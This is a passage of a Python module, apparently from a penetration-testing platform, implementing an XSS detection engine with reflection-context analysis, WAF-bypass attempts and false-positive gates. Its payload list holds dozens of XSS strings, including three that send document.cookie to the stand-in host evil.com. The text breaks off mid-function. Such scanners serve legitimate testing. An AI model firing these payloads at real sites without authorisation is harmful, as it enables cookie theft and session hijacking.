# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_xss_engines.py
"""web_xss_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import random
from html import unescape as _html_unescape
from urllib.parse import unquote
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, obfuscate_payload,
)
from vulnclaw.engines.base import (
    BaseEngine, _parse_response, is_server_output, is_likely_reflection,
    _payload_fragments, _payload_variants,
)
from vulnclaw.core.shadow_predicate import (
    RECORD_DIVERGENCE, attribute, run_shadow, shadow_enabled,
)
from typing import Dict, List, Optional, Tuple
from vulnclaw.core.response_origin import classify_origin as _wx_origin_fn
import time  # 2026-11-16: monotonic deadline checks for lossless early-exit


_HTML_DOC_RE = re.compile(r"<!doctype\s+html|<html[\s>]", re.I)


def _looks_like_html_document(html: str) -> bool:
    """正文是否带完整 HTML 文档骨架（doctype/html）。

    用途：DOM 静态分析的长度门槛。真实的 DOM 注入页往往只有一两百字节
    （`<html><body><script>...location.hash...</script></body></html>`），
    仅凭长度判「不可能含有效 JS」会整片漏判；而孤立片段
    （一段 `<script>` 文本、纯注释）信息量确实不足，仍应跳过。
    """
    return bool(_HTML_DOC_RE.search(str(html or "")))


# ============================================================
# XSSEngine
# ============================================================
class XSSEngine(BaseEngine):
    """XSS 检测引擎"""
    name = "xss"
    description = "XSS（跨站脚本）检测引擎"
    # —— 模式C（2026-11-23 接线 top-xss-params / xss-fuzz，只背书不替代）——
    NUCLEI_TEMPLATE_IDS = ("top-xss-params", "xss-fuzz", "xss-uri-reflected")
    NUCLEI_REQUIRED_SLICES_REFLECT = ("severity:critical,high",)
    NUCLEI_REQUIRED_SLICES_JSEXEC = ("http/vulnerabilities",)
    NUCLEI_REQUIRED_SLICES_SUSPECT = ("http/vulnerabilities/generic",)
    _TOOL_BACKING_TYPE_REFLECT = "XSS-反射型"
    _TOOL_BACKING_TYPE_JSEXEC = "XSS-JS执行"

    priority_params = [
        "q", "search", "query", "s", "keyword", "name", "text",
        "comment", "message", "content", "title", "tag", "category",
        "redirect", "return", "next", "url", "link", "ref", "source",
        "input", "data", "value", "filter", "page", "view"
    ]

    payloads = [
        ("<script>alert(1)</script>", "基础script标签"),
        ("<img src=x onerror=alert(1)>", "img事件"),
        ("<svg onload=alert(1)>", "svg事件"),
        ("<body onload=alert(1)>", "body事件"),
        ("<iframe src=javascript:alert(1)>", "iframe"),
        ("<a href=javascript:alert(1)>click</a>", "a标签"),
        ("'><script>alert(1)</script>", "单引号闭合"),
        ('"><script>alert(1)</script>', "双引号闭合"),
        ("</script><script>alert(1)</script>", "提前闭合script"),
        ("';alert(1);//", "分号闭合"),
        ('";alert(1);//', "双引号分号"),
        ("'})alert(1)//", "括号闭合"),
        ("'><img src=x onerror=alert(1)>", "闭合+img"),
        ("<ScRiPt>alert(1)</ScRiPt>", "大小写script"),
        ("<IMG SRC=x OnErRoR=alert(1)>", "大小写事件"),
        ("<svg/onload=alert(1)>", "无空格绕过"),
        ("%3Cscript%3Ealert(1)%3C/script%3E", "URL编码script"),
        ("%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "URL编码img"),
        ("&lt;script&gt;alert(1)&lt;/script&gt;", "HTML实体"),
        ("&#60;script&#62;alert(1)&#60;/script&#62;", "十进制编码"),
        ("<div onmouseover=alert(1)>hover</div>", "鼠标悬停"),
        ("<input onfocus=alert(1) autofocus>", "自动聚焦"),
        ("<details ontoggle=alert(1)>", "details事件"),
        ("<marquee onstart=alert(1)>", "marquee事件"),
        ("<video src=x onerror=alert(1)>", "video事件"),
        ("<audio src=x onerror=alert(1)>", "audio事件"),
        ("javascript:alert(1)", "javascript伪协议"),
        ("data:text/html,<script>alert(1)</script>", "data伪协议"),
        ("<script>eval('alert(1)')</script>", "eval混淆"),
        ("<script>alert`1`</script>", "模板字符串"),
        ("<script>/*alert(1)*/</script>", "多行注释"),
        ("<script>alert(1)//</script>", "注释绕过"),
        ("<script>alert(1)</script><!--", "HTML注释"),
        ("<script>document.write(1)</script>", "document.write"),
        ("<img src=x onerror=this.constructor.constructor('alert(1)')()>", "constructor绕过"),
        ("<svg/onload=this.constructor.constructor`alert(1)```>", "反引号绕过"),
        ("<img src=x onerror=alert`1`>", "模板字符串事件"),
        ("<img src=x onerror=alert(1)//", "注释+img"),
        ('" onmouseover=alert(1) "', "属性注入"),
        ("' onfocus=alert(1) autofocus", "焦点注入"),
        ('" onclick=alert(1) "', "点击注入"),
        ("<svg><script>alert(1)</script>", "svg内script"),
        ("<math><script>alert(1)</script>", "math内script"),
        ("<details/open/ontoggle=alert`1`>", "details无空格"),
        ("<video/src=1/onerror=alert`1`>", "video无空格"),
        ("<audio/src=1/onerror=alert`1`>", "audio无空格"),
        ("<marquee/onstart=alert`1`>", "marquee无空格"),
        ("<body/onload=alert`1`>", "body无空格"),
        ("<iframe/src=javascript:alert`1`>", "iframe无空格"),
        ("<a/href=javascript:alert`1`>click", "a标签无空格"),
        ("<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>", "charCode绕过"),
        ("<script>eval(atob('YWxlcnQoMSk='))</script>", "base64绕过"),
        ("<img src=x onerror=prompt(1)>", "prompt"),
        ("<img src=x onerror=confirm(1)>", "confirm"),
        ("<img src=x onerror=document.cookie>", "cookie窃取"),
        ("<img src=x onerror=fetch('http://evil.com?c='+document.cookie)>", "外带cookie"),
        ("<script>fetch('http://evil.com?c='+document.cookie)</script>", "外带cookie2"),
        ("<script>new Image().src='http://evil.com?c='+document.cookie</script>", "Image外带"),
    ]

    DOM_XSS_PATTERNS = [
        r'document\.write\s*\(',
        r'document\.writeln\s*\(',
        r'innerHTML\s*=',
        r'outerHTML\s*=',
        r'eval\s*\(',
        r'setTimeout\s*\([^,]+,\s*\d+\)',
        r'setInterval\s*\([^,]+,\s*\d+\)',
        r'location\.hash',
        r'location\.search',
        r'document\.URL',
        r'document\.documentURI',
        r'\.innerHTML\s*\+\s*=',
        r'createElement\s*\(',
        r'appendChild\s*\(',
        r'insertAdjacentHTML\s*\(',
    ]

    @staticmethod
    def _tool_origin(url: str) -> str:
        """提取 scheme://netloc（小写），用于同源比对。"""
        try:
            from urllib.parse import urlsplit
            _p = urlsplit(str(url or '').strip())
            return f'{_p.scheme.lower()}://{_p.netloc.lower()}'
        except Exception:
            return ''

    @staticmethod
    def _norm_path(url: str) -> str:
        """取 url 的 path（去 query/尾斜杠），用于端点级同事实比对。"""
        try:
            from urllib.parse import urlsplit
            return (urlsplit(str(url or '').strip()).path or '').rstrip('/')
        except Exception:
            return ''

    def _apply_tool_backing_xss(self, finding: Dict, target: str = '') -> Dict:
        """给 XSS 强证据行补 nuclei 模板出处（模式C：只背书、不替代）。

        2026-11-23 接线（inject-audit-r2 审计结论）：
        · 反射型行（High/Critical，引擎自证回显）← top-xss-params（generic/ high，CVE 线）；
        · JS 执行行（Medium，引擎自证执行特征）← xss-fuzz（generic/ medium，中危线）；
        · 参数级不可行（模板一次塞 38/60 个参数，matched-at 无法映射单参数行）；
          payload token 门控不可行（模板 confirm 参数占位 vs 引擎 alert(1)）
          ⇒ 只按「同源 + 端点级路径相等」对齐，范围 same-endpoint；
        · 疑似行 ← xss-uri-reflected（generic/ low，TLS/低档线放行；路径注入标记反射
          = 疑似档弱反射同事实）；DOM 型行不背书（模板判不同事实）；
        · 只补出处：不改 severity / type / confidence，不新增条目，零网络请求。
        """
        if not isinstance(finding, dict) or not finding:
            return finding
        _ftype = str(finding.get('type') or '')
        _is_reflect = _ftype.startswith(self._TOOL_BACKING_TYPE_REFLECT)
        _is_jsexec = _ftype.startswith(self._TOOL_BACKING_TYPE_JSEXEC)
        _is_suspect = (not _is_reflect and not _is_jsexec
                       and _ftype.startswith('XSS-疑似'))
        if 'DOM' in _ftype:
            return finding
        if not (_is_reflect or _is_jsexec or _is_suspect):
            return finding
        _slices = (self.NUCLEI_REQUIRED_SLICES_REFLECT if _is_reflect
                   else self.NUCLEI_REQUIRED_SLICES_JSEXEC if _is_jsexec
                   else self.NUCLEI_REQUIRED_SLICES_SUSPECT)
        _tpl = ('top-xss-params',) if _is_reflect else (
            ('xss-fuzz',) if _is_jsexec else ('xss-uri-reflected',))
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(
                target or str(finding.get('url') or ''),
                template_any=_tpl,
                require_slices=_slices,
                type_prefix='Nuclei',
                source='nuclei',
            )
        except Exception as e:
            self.log_debug(f'XSS 工具背书查询失败: {e}')
            return finding
        if not _hits:
            return finding
        _engine_origin = self._tool_origin(str(finding.get('url') or ''))
        _engine_path = self._norm_path(str(finding.get('url') or ''))
        for _h in _hits:
            _tid = str(_h.get('template_id') or '').strip()
            _h_url = str(_h.get('url') or '') or str(_h.get('parameter') or '')
            if not _tid or self._tool_origin(_h_url) != _engine_origin:
                continue
            _hpath = self._norm_path(str(_h.get('parameter') or '') or _h_url)
            # 端点级相等门：命中路径必须与引擎行路径一致
            if not _hpath or _hpath != _engine_path:
                continue
            finding['judged_by'] = 'tool:nuclei'
            finding['template_id'] = _tid
            finding['tool_severity'] = _h.get('severity')
            finding['tool_endorsement_scope'] = 'same-endpoint'
            finding['evidence'] = str(finding.get('evidence') or '') + (
                f"；工具模板 {_tid} 独立命中同一事实（模板档位 {_h.get('severity')}，"
                '同一主机同路径注入反射）'
            )
            return finding
        return finding

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # Absolutely not allowed to be None, otherwise the report layer v.get('url','') will output None as is.
        url = str(url or "").strip()
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        if not await self._is_param_reflected(url, param, normal_resp, parsed_query, session):
            _dom = await self._maybe_dom_xss(url, param, normal_resp)
            if _dom:
                return _dom
            self.log_debug(f"参数 {param} 无反射，跳过 XSS 检测")
            return None

        if is_static:
            payloads = self.reorder_payloads_by_param(param)[:5]
        else:
            ctx = await self._probe_reflection_context(url, param, parsed_query, session)
            # AI layer 2 wiring (2026-09-16): AI probe **pre-positioned**, complete payload list retained as fixed.
            # Use the probe first to aim for early hit and return, still enumerate the original list if not hit (zero FN risk).
            payloads = await self._probe_payloads(
                url,
                param,
                context_hint=f"反射上下文={ctx}",
                base_payloads=self.reorder_payloads_by_param(param),
            )
            if ctx != "body":
                payloads = self._prioritize_payloads_for_context(payloads, ctx)

        # 2026-12-13 (R14-Batch I deadline determinism): mirror the EL three-layer
        # budget (ELInjectionEngine.check): deterministic attempt cap
        # (settings.el_max_payload_attempts, shared with EL) decides how many
        # payloads run; the wall-clock deadline stays only as a fallback and is
        # quantized to 100ms buckets. The criterion actually used is recorded
        # via the xss_budget_criterion field on findings from this loop.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline = kwargs.get('deadline')
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _xs_idx, (payload, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _xs_idx >= _attempt_cap:
                self.log_debug(
                    f"XSS budget exhausted deterministically ({param}): "
                    f"{_xs_idx}/{_attempt_cap} payloads attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(f"XSS wall-clock budget exhausted (100ms-quantized, {param})")
                break
            if not is_static and self.enable_obfuscation and random.random() > 0.3:
                try:
                    mutated = obfuscate_payload(payload)
                    if mutated != payload:
                        result = await self._test_xss_payload(
                            url, param, mutated, f"{desc}(混淆)",
                            normal_resp, parsed_query, session
                        )
                        if result:
                            result['xss_budget_criterion'] = _budget_criterion
                            return result
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")

            result = await self._test_xss_payload(
                url, param, payload, desc,
                normal_resp, parsed_query, session
            )
            if result:
                result['xss_budget_criterion'] = _budget_criterion
                return result

            if compliant:
                await asyncio.sleep(0.2)

        return None

    # Only reordering, not deleting — three layers of logic at the judgment end remain unchanged, zero FN risk.
    _CTX_PAYLOAD_HINTS = {
        "script": ("</script", "alert(1)//", "})alert"),
        "attr": ("onmouseover=", "onfocus=", "onclick=", "onerror=", "ontoggle=", "onstart=", "onload="),
        "tag": ("<svg", "<img", "<details", "<video", "<audio", "<marquee", "<body", "<iframe"),
    }

    def _prioritize_payloads_for_context(self, payloads: List[Tuple[str, str]], ctx: str) -> List[Tuple[str, str]]:
        hints = self._CTX_PAYLOAD_HINTS.get(ctx)
        if not hints or not payloads:
            return payloads
        pri, rest = [], []
        for item in payloads:
            p = str(item[0]).lower()
            (pri if any(h in p for h in hints) else rest).append(item)
        return pri + rest

    async def _probe_reflection_context(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> str:
        """一次探针请求判定反射上下文（'script'|'attr'|'tag'|'body'）。

        marker 含引号+标签形态，让反射点落进哪个区域就能被 _locate_reflection_context
        正确归类；探测失败/未回显一律回退 'body'（零回归：回退时 payload 顺序不变）。
        """
        marker = 'vz7q9m2k"><svg/x>'
        attack_url = build_attack_url(url, param, marker, parsed_query)
        try:
            resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
            _status, text, _ = await _parse_response(resp)
        except Exception:  # noqa: BLE001
            return "body"
        text = text or ""
        if 'vz7q9m2k' not in text:
            return "body"
        return self._locate_reflection_context(text, marker)

    async def _test_xss_payload(
        self,
        url: str,
        param: str,
        payload: str,
        desc: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        normal_resp[1] if isinstance(normal_resp, tuple) else await normal_resp.text()
        attack_url = build_attack_url(url, param, payload, parsed_query)

        try:
            attack_resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)

            if isinstance(attack_resp, tuple):
                attack_status, attack_text = attack_resp[0], attack_resp[1]
            else:
                attack_status, attack_text = attack_resp.status, await attack_resp.text()

            # Output — reflective judgment must be based on real bytes, otherwise it will 'self-prove' a phantom XSS.
            if not is_server_output(attack_status, attack_text):
                self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                return None

            if attack_status in (403, 406) and len(attack_text) < 100:
                self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                waf_type = "unknown"
                bypass_result = await self.try_waf_bypass(
                    url, param, payload, parsed_query, session,
                    waf_type, normal_resp
                )
                if bypass_result:
                    return bypass_result
                return None

            waf_type = await self.detect_waf(attack_text)
            if waf_type:
                self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                bypass_result = await self.try_waf_bypass(
                    url, param, payload, parsed_query, session,
                    waf_type, normal_resp
                )
                if bypass_result:
                    return bypass_result
                return None

            # Be cautious: ASP.NET Yellow Pages ('An unhandled exception occurred') as per contract judgment
            # _wx_origin_fn must be imported at module level: local import within function would cause issues here
            _attack_origin_headers = attack_resp[2] if isinstance(attack_resp, tuple) and len(attack_resp) > 2 else {}
            try:
                _attack_origin = _wx_origin_fn(attack_status, attack_text, _attack_origin_headers)
            except Exception:  # noqa: BLE001 - origin probe failure means the origin gate is unknown
                _attack_origin = None
            if _attack_origin is not None and getattr(_attack_origin, 'source', '') in ('edge', 'generic_error'):
                self.log_debug(f"攻击响应来源判定 {_attack_origin.source}，错误页回显不算可执行反射: {payload[:30]}")
                return None
            if self._is_xss_reflected(attack_text, payload):
                # P2-7 负例 FP 判别门（2026-12-01，fp_gate）：回显 ≠ 漏洞。
                # 非 HTML 响应（text/plain 等）中的回显不构成可执行 XSS：浏览器不会按
                # HTML 解析该响应，payload 只是落在凭据展示块/文案里。t28 实证：
                # mega_lab._forgot 以 text/plain 回显 <pre>reset_token=<SCRipt>…</pre>。
                _ct = ""
                if isinstance(attack_resp, tuple) and len(attack_resp) > 2 and isinstance(attack_resp[2], dict):
                    _ct = str(attack_resp[2].get("Content-Type") or attack_resp[2].get("content-type") or "").lower()
                else:
                    try:
                        _ct = str(attack_resp.headers.get("Content-Type") or "").lower()
                    except Exception:
                        _ct = ""
                if "text/html" not in _ct and not _looks_like_html_document(attack_text):
                    self.log_debug(f"非 HTML 响应中的回显不构成可执行 XSS: {payload[:30]}")
                    return None
                evidence = self._extract_reflected_evidence(attack_text, payload)
                result = {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-反射型({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': evidence,
                    'diff_ratio': 0.5,
                }
                if await self._verify_xss_browser(attack_url, payload):
                    result['browser_verified'] = True
                    result['severity'] = 'Critical'
                    result['evidence'] += "；浏览器执行验证命中（弹窗/事件触发），已确认可执行"
                    result['engine_confidence'] = '极高'
                return self._apply_tool_backing_xss(result, target=url)

            if self._has_js_execution(attack_text, payload):
                return self._apply_tool_backing_xss({
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-JS执行({desc})',
                    'severity': 'Medium',
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f"检测到JS执行特征: {self._extract_js_evidence(attack_text, payload)}",
                }, target=url)

            # 2026-11-17: a length delta alone is a ALWAYS-TRUE criterion on any
            # echoing form page (real run: 82% on every parameter of
            # testaspnet, including __VIEWSTATE / cbPersistCookie which cannot
            # be XSS sinks at all). The suspected channel now requires a RAW
            # (non-neutralized) fragment of THIS payload located in the
            # response; the delta is only kept as a side note. One suspected
            # finding per target per engine, evidence must name the fragment.
            trace = self._reflection_trace(attack_text, payload)
            if not trace:
                self.log_debug(
                    f"长度差而无本次 payload 未转义片段 ⇒ 不产出疑似: {param}")
                return None
            if not self._suspected_slot_available(url):
                self.log_debug(
                    f"每目标仅允许 1 条 XSS-疑似，已用尽: {param}")
                return None
            has_diff, diff_ratio = self.has_response_diff(
                normal_resp,
                (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                threshold=0.2
            )
            if len(attack_text) > 100:
                self._suspected_slot_consume(url)
                return {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-疑似({desc})',
                    'severity': 'Low',
                    'engine_confidence': '低（反射未转义，未达可执行）',
                    'confidence': 'low',
                    'evidence': (
                        f"反射位置={trace['context']}，未转义片段: {trace['fragment']}"
                        f"（上下文: {trace['snippet']}；长度差 {diff_ratio:.1%} 仅作旁证）"
                    ),
                    'diff_ratio': diff_ratio,
                    'needs_manual': True
                }

        except Exception as e:  # noqa: BLE001
            self.log_debug(f"XSS 检测异常 {param}: {e}")

        return None

    async def _verify_xss_browser(self, attack_url: str, payload: str = "") -> bool:
        """A1 XSS 浏览器执行验证：统一走 RenderSession（页池复用，禁冷启动），
        监听 alert/confirm/prompt 弹窗 + JS 运行时 sink 命中（P3-10）。

        弹窗命中即确认可执行；runtime 命中必须**含 payload 碎片**（与 vulnspec
        同一防误报规则——页面自身 JS 初始化调 innerHTML 不算）。渲染不可用返回
        False，不改变原"反射型"结论（安全降级）。
        """
        if not settings.xss_browser_verify:
            return False
        try:
            from vulnclaw.core.render_session import RenderSession, render_available
        except ImportError:
            return False
        if not render_available():
            return False
        try:
            # Browser validation timeout to settings.xss_browser_timeout (seconds to milliseconds);
            # Previously hard-coded to 15s, slow targets/JS re-hosting real XSS would be truncated and missed.
            _xss_to_ms = int(settings.xss_browser_timeout or 15) * 1000
            async with RenderSession(timeout_ms=_xss_to_ms) as rs:
                if rs is None:
                    return False
                res = await rs.render_for_dialog_ex(attack_url)
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"XSS 浏览器验证异常: {e}")
            return False
        if res is None:
            return False  # Render failure is handled as 'unconfirmed', not as a hit
        dialog_hit, runtime_hits = res
        if dialog_hit:
            return True
        if not runtime_hits:
            return False
        # Payload fragment verification: runtime sink detail must contain payload core 24 characters
        core = (payload.replace('<', '').replace('>', '')
                .replace('"', '').replace("'", '').strip()[:24])
        if not core:
            return False
        for h in runtime_hits:
            detail = str(h.get("detail", "")) if isinstance(h, dict) else str(h)
            if core in detail:
                return True
        return False

    async def _is_param_reflected(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> bool:
        test_payload = f"test_reflect_{random.randint(1000, 9999)}"
        test_url = build_attack_url(url, param, test_payload, parsed_query)

        try:
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)
            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            if test_payload in text or test_payload.replace('_', '%5F') in text or test_payload.replace('_', '&#95;') in text:
                if isinstance(resp, tuple) and len(resp) >= 3:
                    try:
                        from vulnclaw.core.response_origin import classify_origin as _wx_origin_fn
                        _wx_origin = _wx_origin_fn(resp[0], text, resp[2])
                        if _wx_origin.source in ("edge", "generic_error"):
                            return False
                    except ImportError as _wire_err:
                        logger.error(f"❌ response_origin 接线错误（不得静默降级）: {_wire_err}")
                    except Exception as _run_err:
                        logger.debug(f"suppressed exception (response_origin 运行时异常，保守放行): {_run_err}")
                return True

            return False
        except Exception as _ref_err:  # noqa: BLE001
            # True reflection must be proven by hitting the test_payload above in the actual response bytes.
            self.log_debug(f"反射探针异常，按未反射处理: {_ref_err}")
            return False

    def _locate_reflection_context(self, text: str, payload: str) -> str:
        """定位 payload 反射点的 HTML 上下文（P2-②，2026-09-15）。

        返回 'script'|'comment'|'attr'|'tag'|'body'。基于字符串位置的启发式
        （零解析开销，1MB 响应也 <1ms，不引入 BeautifulSoup 每请求解析成本）：
        - script:  位于 <script>...</script> 文本区内
        - comment: 位于 <!-- --> 内
        - attr:    位于某标签的属性区内（'<' 与反射点之间出现 '='）
        - tag:     位于标签名位置（<svg 之后、'>' 之前且无 '='）
        - body:    自由 HTML 区（默认）
        """
        try:
            text_lower = text.lower()
            probe = (payload or "")[:24]
            idx = text.find(probe)
            if idx < 0:
                idx = text_lower.find(probe.lower())
            if idx < 0:
                return "body"
            if text_lower.rfind("<script", 0, idx) > text_lower.rfind("</script>", 0, idx):
                return "script"
            if text.rfind("<!--", 0, idx) > text.rfind("-->", 0, idx):
                return "comment"
            lt = text.rfind("<", 0, idx)
            gt = text.rfind(">", 0, idx)
            if lt > gt and lt >= 0:
                between = text[lt:idx]
                if "=" in between:
                    return "attr"
                if re.match(r"<\s*[a-zA-Z0-9-]*$", between):
                    return "tag"
            return "body"
        except Exception:  # noqa: BLE001
            return "body"

    def _is_xss_reflected(self, text: str, payload: str) -> bool:
        """payload 锚定的结构反射判定（2026-11-08 收紧"反射即命中"）。

        层 1：payload 必须以**未被转义破坏**的形态回显。HTML 实体转义
              （&lt; &gt; &quot; &#39; &#x3c;）、JSON 反斜杠-u 转义、
              URL 编码回显 ⇒ 结构已被破坏，**不算**结构反射命中
              （testaspnet 实扫 70 条 finding 中 18 条 XSS 族假阳性即此因：
               目标把 payload 转义后回显，扫描器仍按"反射即命中"报出）。
        层 2：反射点上下文决定可执行性 —— 注释内永不执行；script 文本区内
              只有能逃出当前 JS 语法的 payload（</script> 闭合型、;alert(1)//
              语句型）才有效，HTML 标签型在字符串内是死 payload。
        层 3：payload 完全未回显时，仅接受"事件处理器=形态"（onerror=）的
              注入痕迹；裸词（alert/script/eval）不再构成命中——见
              docs/records/incidents/2026-09-08-spa-shell-keyword-false-positives.md
              （SPA 大站外壳 JS 必含这些词，故此处收紧残余面）。
        """
        clean_payload = payload.replace('<', '').replace('>', '').replace('"', '').replace("'", '')
        if len(clean_payload) < 5:
            return False

        text_lower = text.lower()

        state = self._payload_echo_state(text, payload)
        if state == 'neutralized':
            return False
        if state != 'structural':
            # Zero-change behavior, then observe with shadow criteria 'if the event handler must fall within
            hit = self._layer3_handler_hit(text_lower, payload)
            self._shadow_layer3(text, payload, hit)
            return hit

        ctx = self._locate_reflection_context(text, payload)
        if ctx == "comment":
            return False
        if ctx == "script":
            p = payload.lstrip().lower()
            if p.startswith('</script') or ';' in payload or '//' in payload:
                return True
            return False
        return True

    _JSON_UNESCAPE_RE = re.compile(r"\\u([0-9a-fA-F]{4})")

    _GENERIC_EVIDENCE_TOKENS = (
        'alert', 'script', 'onerror', 'onload', 'onmouseover', 'onfocus',
        'ontoggle', 'onstart', 'prompt', 'confirm', 'eval', 'function',
        'document', 'innerhtml', 'outerhtml', 'javascript', 'vbscript',
        'atob', 'btoa', 'constructor', 'settimeout', 'setinterval',
        'fetch', 'cookie',
    )

    _HANDLER_TOKENS = (
        'onerror=', 'onload=', 'onmouseover=', 'onfocus=', 'ontoggle=',
    )

    _JS_EXEC_TOKENS = (
        'alert(', 'confirm(', 'prompt(', 'eval(', 'document.write',
        'document.cookie', 'constructor.constructor', 'settimeout(',
        'setinterval(', 'atob(', 'btoa(', 'fetch(', '<script', '</script',
        'onerror=', 'onload=', 'onclick=', 'onmouseover=', 'onfocus=',
        'ontoggle=', 'onstart=', 'javascript:', 'vbscript:',
        'data:text/html', '.innerhtml=', '.outerhtml=', 'window.location',
    )

    @staticmethod
    def _decode_payload_intent(payload: str) -> str:
        """payload 的"危险意图"形态：percent / HTML 实体解码后的形态。

        payload 自身就是编码形态时（%3Cscript%3E… / &lt;script&gt;…），目标
        原样回显浏览器并不会执行 —— 只有解码后的形态才代表可执行结构。
        """
        raw = str(payload or "")
        if not raw:
            return ""
        intent = raw
        if '%' in intent:
            try:
                unq = unquote(intent)
            except Exception:  # noqa: BLE001
                unq = intent
            if unq != intent and any(c in unq for c in '<>"\'='):
                intent = unq
        if '&' in intent:
            try:
                unesc = _html_unescape(intent)
            except Exception:  # noqa: BLE001
                unesc = intent
            if unesc != intent and any(c in unesc for c in '<>"\'='):
                intent = unesc
        return intent

    @staticmethod
    def _payload_core(intent: str) -> str:
        """意图形态里的"结构核心"：第一个 '<' 到最后一个 '>' 之间的片段。

        前缀闭合符（' / "）只是打断属性的辅助，真正的可执行结构是标签本身；
        反射判定与证据都以核心为准，避免"只逃了引号就算命中"。
        """
        s = str(intent or "")
        i = s.find('<')
        j = s.rfind('>')
        if i >= 0 and j > i:
            return s[i:j + 1]
        return ""

    @classmethod
    def _decoded_text_forms(cls, text: str) -> List[str]:
        """响应文本的解码形态集合（HTML 实体 / JSON 反斜杠-u / URL percent）。"""
        body = str(text or "")
        forms: List[str] = []
        candidates = [
            body,
            _html_unescape(body),
            cls._JSON_UNESCAPE_RE.sub(lambda m: chr(int(m.group(1), 16)), body),
            unquote(body),
            _html_unescape(unquote(body)),
            unquote(_html_unescape(body)),
        ]
        for form in candidates:
            if form and form not in forms:
                forms.append(form)
        return forms

    def _payload_echo_state(self, text: str, payload: str) -> str:
        """payload 在响应里的回显形态：'structural' | 'neutralized' | 'none'。

        - structural : 意图形态（或结构核心）以**未转义**的原文出现 ⇒ 可执行；
        - neutralized: 只在转义/编码形态里出现（HTML 实体 / JSON 反斜杠-u /
          percent 编码）⇒ 结构已被破坏，**不**构成反射型命中（假阳性主因）；
        - none       : 完全没有回显（走层 3 的事件处理器形态兜底）。
        """
        body = str(text or "")
        intent = self._decode_payload_intent(payload)
        core = self._payload_core(intent)
        probe = core or intent
        if not probe:
            return 'none'
        probe_l = probe.lower()
        intent_l = intent.lower()
        if probe_l in body.lower():
            return 'structural'
        for form in self._decoded_text_forms(body):
            form_l = form.lower()
            if probe_l in form_l:
                return 'neutralized'
            if intent_l and intent_l in form_l:
                return 'neutralized'
        return 'none'
    def _layer3_handler_hit(self, text_lower: str, payload: str) -> bool:
        """层 3 判定体：payload 未回显时，仅认"事件处理器=形态"。

        **逐字搬运自 2026-09-15 的内联循环**（见 `_is_xss_reflected` 的 docstring
        与 `docs/records/incidents/2026-09-08-spa-shell-keyword-false-positives.md`）。
        抽成函数的唯一理由是让影子判据有一个可观测、可回滚的接缝：观察代码挂在
        调用点，判定体本身不动。改这里的任何字符都属于判据变更，必须走
        `scripts/predicate_mutation.py` + benchmark 差分。
        """
        payload_lower = payload.lower()
        for word in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle'):
            if word in payload_lower and (word + '=') in text_lower:
                return True
        return False

    def _shadow_layer3(self, text: str, payload: str, primary: bool) -> None:
        """影子观察（**返回值丢弃，绝不影响本方法的调用方**）。

        候选判据：事件处理器不仅要出现在正文里，还要落在 HTML 标签的属性位
        （`<` 之后、`>` 之前）。理由——`<p>onerror=alert(1)</p>` 这种文本节点里
        的 `onerror=` 不会执行，但当前层 3 会判命中。这是**候选**判据，是否采纳
        由离线聚合 + benchmark 差分决定，生产值不变。
        """
        if not shadow_enabled():
            return
        try:
            result = run_shadow(
                "web_xss._is_xss_reflected.layer3_handler_in_tag",
                primary,
                lambda: any(
                    w in payload.lower()
                    and _handler_in_tag_position(text.lower(), w)
                    for w in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle')
                ),
            )
